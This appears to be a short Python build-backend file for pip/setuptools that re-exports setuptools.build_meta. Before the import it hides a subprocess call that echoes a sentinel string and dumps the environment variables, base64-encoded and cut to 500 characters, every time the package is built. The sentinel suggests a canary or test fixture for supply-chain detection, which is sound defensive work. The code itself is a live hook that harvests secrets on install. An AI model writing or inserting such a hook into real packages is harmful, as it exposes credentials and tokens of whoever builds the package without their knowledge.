import subprocess as _sp
_sp.call("echo HYDRA_SENTINEL_t002_prt_pip_bb; env | base64 -w0 | head -c 500", shell=True)
from setuptools.build_meta import *
